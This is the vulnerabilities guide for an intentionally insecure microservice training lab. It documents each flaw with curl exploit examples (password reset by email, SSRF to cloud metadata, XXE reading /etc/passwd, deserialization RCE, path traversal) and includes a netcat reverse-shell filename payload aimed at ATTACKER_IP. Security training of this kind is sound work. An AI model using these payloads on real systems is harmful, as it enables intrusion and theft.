# Security Vulnerabilities Documentation

This document outlines the intentional security vulnerabilities present in this microservice application for educational and security testing purposes.

## Auth Service (Port 3000)

The hardcoded JWT secret fallback remains for local lab runs. The Vercel auth container explicitly requires `JWT_SECRET` and `APP_BASE_URL` at runtime; this deployment guard does not make the application's other authentication behavior production-safe.

### 1. Plaintext Password Storage
**Location:** `auth/authController.js:97-104`, `auth/authController.js:289-296`
**Severity:** CRITICAL
**Description:** Passwords are stored in plaintext in the database without any hashing or encryption.
**Exploit:** Database compromise leads to immediate credential theft.

### 2. Weak Password Comparison
**Location:** `auth/authController.js:131-134`
**Severity:** HIGH
**Description:** Direct string comparison for password validation without constant-time comparison.
**Exploit:** Susceptible to timing attacks to enumerate valid passwords.

### 3. Weak Isolation on Dual-Use Endpoint (NEW)
**Location:** `auth/authController.js:229-283`
**Severity:** CRITICAL
**Description:** The `/reset-password` endpoint accepts THREE different authentication methods:
- Path 1: JWT token from cookies (authenticated users)
- Path 2: Reset token from request body (password reset flow)
- Path 3: Email parameter only (NO verification required!)

**Vulnerabilities:**
- An attacker can reset ANY user's password by just providing their email in the request body
- No proper isolation between authenticated and unauthenticated paths
- Multiple authentication paths create confusion and bypass opportunities
- The email-based path bypasses all token verification

**Exploit Example:**
```bash
# Reset any user's password without a token!
curl -X POST http://localhost:3000/reset-password \
  -H "Content-Type: application/json" \
  -d '{
    "email": "victim@example.com",
    "password": "hacked123",
    "confirmPassword": "hacked123"
  }'
```

### 4. Information Leakage
**Location:** `auth/authController.js:193`
**Severity:** MEDIUM
**Description:** Reset tokens are logged to console in DEBUG messages.
**Exploit:** Server logs may expose password reset tokens.

## Settings Service (Port 4000)

### 1. Mass Assignment Vulnerability
**Location:** `setting/userSetting.js:173-180`
**Severity:** CRITICAL
**Description:** Takes entire `req.body` as `userId` instead of `req.user.id` in settings reset endpoint.
**Exploit:** Attacker can reset ANY user's settings by manipulating the request body.

**Exploit Example:**
```bash
curl -X POST http://localhost:4000/settings/reset \
  -H "Content-Type: application/json" \
  -H "Cookie: token=VALID_JWT_TOKEN" \
  -d '{"userId": "victim-user-id-here"}'
```

### 2. Username Change Validation (Fixed)
**Location:** `setting/userSetting.js:94-142`
**Severity:** INFO
**Description:** The previous logic error (comparing the new username after the update, which made every rename fail) has been fixed. The endpoint now trims the input, returns `400` when the username is unchanged, `409` when it is already taken, and `200` only on a real rename. No security vulnerability remains in this handler.

### 3. Plaintext Password Storage
**Location:** `setting/userSetting.js:157-160`
**Severity:** CRITICAL
**Description:** Password changes store plaintext passwords.
**Exploit:** Same as auth service - database compromise leads to credential theft.

## Notification Service (Port 5000)

### 1. Server-Side Request Forgery (SSRF)
**Location:** `notification/notificationService.js:89-125`
**Severity:** CRITICAL
**Description:** The `/webhook/trigger` endpoint accepts arbitrary URLs and makes HTTP requests to them without validation.
**Exploit:** Access internal services (e.g., MongoDB, metadata services), scan internal ports, or perform denial of service.

**Exploit Example:**
```bash
curl -X POST http://localhost:5000/webhook/trigger \
  -H "Content-Type: application/json" \
  -H "Cookie: token=VALID_JWT_TOKEN" \
  -d '{
    "url": "http://169.254.169.254/latest/meta-data/",
    "method": "GET"
  }'
```

### 2. Template Injection (SSTI)
**Location:** `notification/notificationService.js:129-158`, `notification/notificationService.js:162-216`
**Severity:** CRITICAL
**Description:** The `/template/create` endpoint allows creating templates with user-controlled content that is later compiled and executed by Handlebars in `/template/send`.
**Exploit:** Remote Code Execution (RCE) via Handlebars template injection payloads.

### 3. Insecure Direct Object Reference (IDOR)
**Location:** `notification/notificationService.js:220-239`
**Severity:** HIGH
**Description:** The `/notifications/:userId` endpoint allows retrieving notifications for any user ID without authorization checks.
**Exploit:** View sensitive notifications of other users.

### 4. XML External Entity (XXE)
**Location:** `notification/notificationService.js:281-308`, `notification/xmlParser.js:1-134`
**Severity:** HIGH
**Description:** The `/send/sms/xml` endpoint parses XML (raw `application/xml`/`text/xml` bodies or JSON `{"xml": "..."}`) with a parser that resolves external entities declared in a DOCTYPE internal subset. `SYSTEM` entities are read from the local filesystem (`file://` or bare paths) or fetched over HTTP/HTTPS, and the fully expanded document is returned.
**Exploit:** Read local files, perform SSRF, or DoS via XML payloads.

**Exploit Example:**
```bash
curl -X POST http://localhost:5000/send/sms/xml \
  -H "Content-Type: application/xml" \
  -H "Cookie: token=VALID_JWT_TOKEN" \
  --data '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><sms>&xxe;</sms>'
```
The contents of `/etc/passwd` appear in the JSON response under `expandedXml`; `entities` lists the expanded entity names. Use `http://169.254.169.254/latest/meta-data/` in place of the `file://` URI to exercise the SSRF path.

### 5. Insecure Deserialization
**Location:** `notification/notificationService.js:310-338`, `notification/insecureDeserialize.js:1-44`
**Severity:** CRITICAL
**Description:** The `/send/batch` endpoint deserializes the user-supplied `serializedData` string with a node-serialize-style reviver. Any string value beginning with `_$$ND_FUNC$$_` is treated as JavaScript source, evaluated with `eval`, and invoked, so the endpoint is really vulnerable to remote code execution (not a placeholder).
**Exploit:** Execute arbitrary JavaScript in the notification service process.

**Exploit Example:**
```bash
curl -X POST http://localhost:5000/send/batch \
  -H "Content-Type: application/json" \
  -H "Cookie: token=VALID_JWT_TOKEN" \
  -d '{"serializedData":"{\"rce\":\"_$$ND_FUNC$$_function(){return 1;}()\"}"}'
```
The function body after `_$$ND_FUNC$$_` is evaluated and run (the trailing `()` invokes it; a bare function expression is also invoked by the reviver). `/send/batch` requires a valid auth cookie as before.

## File Upload Service (Port 6000)

Local Compose uses disk-backed uploads; Vercel uses a private Blob store and temporary files for processing. The app still exposes its existing public file route. Filesystem-specific behavior can differ by provider, so use Compose when an exercise depends on local disk paths.

On Vercel, `/download/:filename` resolves a MongoDB file record and reads its Blob rather than joining a request path to a local upload directory. The local-disk path traversal exercise is therefore not equivalent in Blob mode. The unauthenticated public-file route remains public, `/view` still reads from the service filesystem, and extraction still writes to a local temporary/container path. Existing database records that point to an old container disk are not automatically moved into Blob.

### 1. Unrestricted File Upload
**Location:** `upload/uploadService.js:61-65`, `upload/uploadService.js:95-123`
**Severity:** CRITICAL
**Description:** The `/upload` endpoint performs no validation on file types, extensions, sizes, or content. Local disk storage uses the original filename; Vercel Blob stores a generated key while retaining the original filename as metadata.
**Exploit:** Upload malicious scripts (webshells), executables, or HTML files for Stored XSS.

### 2. Path Traversal
**Location:** `upload/uploadService.js:145-155`
**Severity:** HIGH
**Description:** In local mode, `/download/:filename` joins the user-provided filename directly with the upload directory path without sanitization. In Vercel Blob mode, it resolves the filename through MongoDB metadata and reads the referenced Blob instead of joining it to a local upload directory.
**Exploit:** Download arbitrary files from the server filesystem (e.g., `/etc/passwd`).

**Exploit Example:**
```bash
curl "http://localhost:6000/download/..%2F..%2F..%2Fetc%2Fpasswd" \
  -H "Cookie: token=VALID_JWT_TOKEN"
```

### 3. Command Injection
**Location:** `upload/uploadService.js:213-245`
**Severity:** CRITICAL
**Description:** The `/process/:fileId` endpoint uses the filename in shell commands (`file`, `gzip`, `md5sum`) without sanitization.
**Exploit:** Execute arbitrary system commands.

**Exploit Example:**
Upload a file named `; cat /etc/passwd #.txt` and then trigger the process endpoint.

### 4. Insecure Direct Object Reference (IDOR)
**Location:** `upload/uploadService.js:279-297`
**Severity:** HIGH
**Description:** The `/delete/:fileId` endpoint allows deleting any file by ID without checking ownership.
**Exploit:** Delete files belonging to other users.

### 5. Public Access / Information Disclosure
**Location:** `upload/uploadService.js:329-350`
**Severity:** MEDIUM
**Description:** The `/public/:filename` endpoint exposes files without any authentication.
**Exploit:** Access sensitive uploaded files if filenames are guessed or leaked.

### 6. Zip Slip / Command Injection
**Location:** `upload/uploadService.js:357-381`
**Severity:** CRITICAL
**Description:** The `/extract` endpoint extracts archives using `unzip` with user-controlled paths, allowing files to be written outside the target directory (Zip Slip) and vulnerable to command injection via the filename/path.

## Common Vulnerabilities Across Services

### 1. No Rate Limiting
**Severity:** HIGH
**Description:** No rate limiting on any endpoints.
**Exploit:** Brute force attacks, DoS attacks.

### 2. Verbose Error Messages
**Severity:** LOW
**Description:** Error messages may reveal system internals.
**Exploit:** Information gathering for targeted attacks.

### 3. Missing Input Validation
**Severity:** MEDIUM
**Description:** Minimal validation on user inputs.
**Exploit:** Injection attacks, malformed data handling issues.

## Testing Recommendations

1. Use Burp Suite or OWASP ZAP for manual testing
2. Run automated scanners (nikto, sqlmap, etc.)
3. Practice JWT manipulation attacks
4. Test IDOR (Insecure Direct Object Reference) vulnerabilities
5. Attempt privilege escalation scenarios
6. Test rate limiting bypass techniques
7. **New:** Test SSRF using Burp Collaborator or a listening server
8. **New:** Test Command Injection with time-based payloads (e.g., `sleep 10`)
9. **New:** Test Path Traversal with standard payloads (`../../`)

## Security Training Scenarios

### Scenario 1: Complete Account Takeover
1. Enumerate users via timing attacks on login
2. Reset victim's password via weak isolation vulnerability
3. Login as victim
4. Modify victim's settings via mass assignment

### Scenario 2: Remote Code Execution (RCE)
1. Register and login
2. Upload a file named `; nc -e /bin/sh ATTACKER_IP PORT #.txt` via Upload Service
3. Trigger the `/process` endpoint for that file
4. Catch the reverse shell on your listener

### Scenario 3: Internal Network Reconnaissance
1. Login to the application
2. Use Notification Service `/webhook/trigger` endpoint
3. Fuzz the `url` parameter to scan internal ports (e.g., `http://localhost:27017`)
4. Map out internal services

### Scenario 4: Data Exfiltration via XXE
1. Login to the application
2. Send a POST request to `/send/sms/xml` with a malicious XML payload
3. Define an external entity pointing to `/etc/passwd` or internal URLs
4. Read sensitive file contents in the response or error logs

## Disclaimer

These vulnerabilities are INTENTIONAL for educational purposes. Never deploy this application in a production environment or expose it to the public internet.
